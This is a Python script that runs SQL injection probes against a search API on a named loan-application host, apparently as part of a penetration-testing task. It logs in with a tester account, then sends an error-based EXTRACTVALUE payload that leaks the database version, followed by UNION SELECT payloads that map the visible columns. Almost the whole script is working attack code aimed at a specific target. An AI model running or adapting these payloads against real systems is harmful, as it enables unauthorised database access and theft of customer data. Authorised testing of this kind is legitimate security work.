#!/usr/bin/env python3
"""Task 1 SQLi - connection + injection DEBUG probe (tester: Sarthi / sarthi.darji8).
Prints raw HTTP code + body at each step so we can see exactly what the internal
app returns. Run on the VM, paste the full output back.
"""
import subprocess, json, urllib.parse

H    = "s15.loan.flexicred.world"   # domain only - let DNS resolve, no --resolve IP override
JAR  = "union.jar"
USER = "sarthi.darji8"
PASS = "REDACTED_PASSWORD"

def curl(args, t=30):
    """Return (http_code, body, curl_stderr). Uses -w to append the code."""
    p = subprocess.run(args + ["-w", "\n<<<HTTP:%{http_code}>>>"],
                       capture_output=True, text=True, timeout=t)
    out = p.stdout
    code = ""
    if "<<<HTTP:" in out:
        out, code = out.rsplit("<<<HTTP:", 1)
        code = code.strip(">\n ")
    return code, out, p.stderr

def show(title, code, body, err, n=700):
    print(f"\n===== {title} =====")
    print("HTTP:", code or "(no connection)")
    if err.strip():
        print("curl-stderr:", err.strip()[:300])
    print("body[:%d]:" % n)
    print(body[:n])

for SCHEME in ("https", "http"):
    base = f"{SCHEME}://{H}"
    print("\n" + "#"*70)
    print(f"# SCHEME={SCHEME}  ({base} - domain only, DNS decides the IP)")
    print("#"*70)

    # 1) connectivity + login
    code, body, err = curl(["curl","-sk","-v","-m","15","-c",JAR] +
        ["-H","content-type: application/json",
         "-d", json.dumps({"username":USER,"password":PASS,"admin":False}),
         f"{base}/api/auth/login"])
    show("1) LOGIN", code, body, err)
    if not code:
        print(">> no connection on this scheme/port; trying next")
        continue

    def search(q, label):
        url = f"{base}/api/requests/search?q=" + urllib.parse.quote(q, safe="")
        c,b,e = curl(["curl","-sk","-m","20","--path-as-is","-b",JAR, url])
        show(label, c, b, e)
        return b

    # 2) benign search -> shows the normal response SHAPE + field names
    search("a", "2) BENIGN search q=a  (note the JSON shape + key names)")

    # 3) confirm injection reaches DB (error-based ORDER BY)
    search("x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,@@version)))#",
           "3) ERROR-BASED probe (expect XPATH leak of @@version if injectable)")

    # 4) UNION with 6 integer columns -> do we get a synthetic row back?
    search("' UNION SELECT 1,2,3,4,5,6-- -",
           "4) UNION 6 ints  (look for a row containing 1..6)")

    # 5) UNION with a marker string in each position -> which column is visible?
    search("' UNION SELECT 0x4d31,0x4d32,0x4d33,0x4d34,0x4d35,0x4d36-- -",
           "5) UNION markers M1..M6  (which field shows M3 = our col #3?)")

    break  # first scheme that connects is enough
print("\n--- done. paste everything above. (Sarthi) ---")
